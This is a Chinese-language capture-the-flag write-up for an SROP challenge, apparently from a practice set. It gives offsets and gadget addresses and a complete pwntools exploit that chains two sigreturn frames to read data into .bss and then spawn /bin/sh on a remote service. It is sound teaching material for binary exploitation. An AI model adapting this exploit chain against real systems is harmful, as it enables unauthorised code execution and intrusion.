# 05-srop — 思路

- 来源：wp.doc（SROP 部分）；题目文件 `题目/chall`
- exp：`exp.py`

## 一句话
栈溢出 + `rax=15` + syscall → 内核从栈上恢复整组寄存器，一次控制全部寄存器，
先用一次 SROP 把第二段 payload 读进 .bss，再用第二次 rt_sigreturn 执行 execve。

## 关键参数
| 项 | 值 |
|---|---|
| 覆盖到返回地址 | `0x80` |
| pop rax; ret | `0x40106E` |
| syscall; ret | `0x401070` |
| BSS | `0x402000` |
| SigreturnFrame 大小 | 248 字节（len(bytes(SigreturnFrame())) 现算） |
| 第一次发送 | 0x80 + 24 + 248 = 400 字节 |
| 远程 | `HOST:PORT`（练习环境） |

## 两个关键点
1. **必须先让 rax=15**：`pop rax; 15; syscall` 才触发 rt_sigreturn
2. **frame 的 rsp 决定回头从哪弹**：frame1.rsp=BSS，于是 read 之后 `syscall; ret` 从 bss 弹第二段链

## 注意
- binary 里没有 "/bin/sh"，栈地址未知、.bss 全 0 → 所以要用 read 先写进 .bss
- 全程不需要 libc 地址，也不需要泄露

## 完整 exp

```python
﻿#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
05-srop（amd64）—— 题目：题目/chall
来源：wp.doc 里的完整 exp

思路：
 1. 漏洞点：packet 里 sub rsp,0x80 之后 read(0, rsp, 0x200)，缓冲只有 0x80 却读 0x200
    → 填满 0x80 后就是返回地址
 2. SROP：x86-64 上 rt_sigreturn 的系统调用号是 15；执行 syscall 时若 rax=15，
    内核会从栈顶读 248 字节的 Sigcontext，并把里面的寄存器原样恢复（含 rip、rsp）
 3. 第一段：pop_rax + 15 + syscall 触发 rt_sigreturn，frame1 把 rax/rdi/rsi/rdx 设成 read 参数，
    rsp=BSS、rip 指回 syscall → 变成 read(0, BSS, n)，把 "/bin/sh" 和第二次的 frame 写到 .bss
 4. 衔接：syscall; ret 尾部有 ret，会从 rsp 弹地址；frame1 的 rsp=BSS，
    read 返回后 ret 正好弹出 BSS 里的第二段链 → 拿到第二次 rt_sigreturn
 5. 第二段：pop_rax + 15 + syscall 触发第二次 rt_sigreturn，frame2 里 rax=59、rdi→"/bin/sh"，
    下一次 syscall 即 execve("/bin/sh",0,0)，全程不需要 libc、不需要泄露地址

关键参数：pop_rax=0x40106E；syscall=0x401070；BSS=0x402000；覆盖偏移 0x80；
         第一次发送 0x80+24+248=400 字节
"""
from pwn import *

context(arch='amd64', os='linux', log_level='debug')
elf = ELF('./chall')

pop_rax = 0x40106E
syscall = 0x401070
BSS     = 0x402000

FRAME_SZ = len(bytes(SigreturnFrame()))
STR      = BSS + 24 + FRAME_SZ
# ---------- 第二段：execve("/bin/sh", 0, 0) ----------
f2 = SigreturnFrame()
f2.rax = 59          # execve
f2.rdi = STR         # "/bin/sh" 在 bss 里的地址
f2.rsi = 0
f2.rdx = 0
f2.rip = syscall     # 恢复后直接再执行 syscall
stage2  = p64(pop_rax) + p64(15) + p64(syscall)
stage2 += bytes(f2)
stage2 += b'/bin/sh\x00'
# ---------- 第一段：read(0, bss, n)，把 stage2 写进 bss ----------
f1 = SigreturnFrame()
f1.rax = 0           # read
f1.rdi = 0           # fd 0
f1.rsi = BSS         # buf
f1.rdx = len(stage2) # count
f1.rsp = BSS         # read 返回后 ret 从 bss 弹出第二段
f1.rip = syscall
payload  = b'A' * 0x80
payload += p64(pop_rax) + p64(15) + p64(syscall)
payload += bytes(f1)
io = remote('HOST:PORT', 32792)   # 比赛时改成题目地址；本地调试用 process('./chall')
io.recvuntil(b'packet> ')
io.send(payload)
sleep(0.3)
io.send(stage2)
io.interactive()

# ── 小抄：中文提示必须 .encode() ──────────────────────────────
# b'请选择操作：'         ❌ SyntaxError：bytes 字面量只允许 ASCII
# '请选择操作：'.encode()  ✅ 先 str 再编码成 bytes（默认 utf-8）
```
